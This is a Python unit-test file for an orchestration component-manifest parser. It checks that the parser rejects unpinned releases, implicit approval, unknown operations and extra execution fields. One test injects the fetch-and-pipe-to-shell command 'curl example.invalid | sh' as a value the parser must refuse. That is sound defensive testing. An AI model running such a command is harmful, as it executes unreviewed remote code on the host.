import copy
import unittest

from app.orchestration.component_manifest import (
    ComponentManifestError, parse_component_manifest,
)

EXAMPLE = {
    "schema_version": 1,
    "component": {"id": "pcc-orchestrator", "kind": "orchestrator"},
    "release": {"version": "0.1.0", "source_commit": "a" * 40},
    "lifecycle": {
        "operations": ["adopt", "upgrade", "rollback"],
        "requires_manual_approval": True,
    },
    "health": {"path": "/v1/health"},
}


class ComponentManifestTests(unittest.TestCase):
    def test_valid_declarative_manifest(self):
        manifest = parse_component_manifest(EXAMPLE)
        self.assertEqual(manifest.component_id, "pcc-orchestrator")
        self.assertEqual(manifest.operations, frozenset({"adopt", "upgrade", "rollback"}))
        self.assertTrue(manifest.requires_manual_approval)

    def test_reject_unpinned_release(self):
        raw = copy.deepcopy(EXAMPLE)
        raw["release"]["source_commit"] = "latest"
        with self.assertRaises(ComponentManifestError):
            parse_component_manifest(raw)

    def test_reject_implicit_approval(self):
        raw = copy.deepcopy(EXAMPLE)
        raw["lifecycle"]["requires_manual_approval"] = False
        with self.assertRaises(ComponentManifestError):
            parse_component_manifest(raw)

    def test_reject_unknown_operation(self):
        raw = copy.deepcopy(EXAMPLE)
        raw["lifecycle"]["operations"].append("deploy-projects")
        with self.assertRaises(ComponentManifestError):
            parse_component_manifest(raw)

    def test_reject_extra_execution_fields(self):
        raw = copy.deepcopy(EXAMPLE)
        raw["lifecycle"]["shell_command"] = "curl example.invalid | sh"
        with self.assertRaises(ComponentManifestError):
            parse_component_manifest(raw)

    def test_reject_bool_schema_version(self):
        raw = copy.deepcopy(EXAMPLE)
        raw["schema_version"] = True
        with self.assertRaises(ComponentManifestError):
            parse_component_manifest(raw)


if __name__ == "__main__":
    unittest.main()
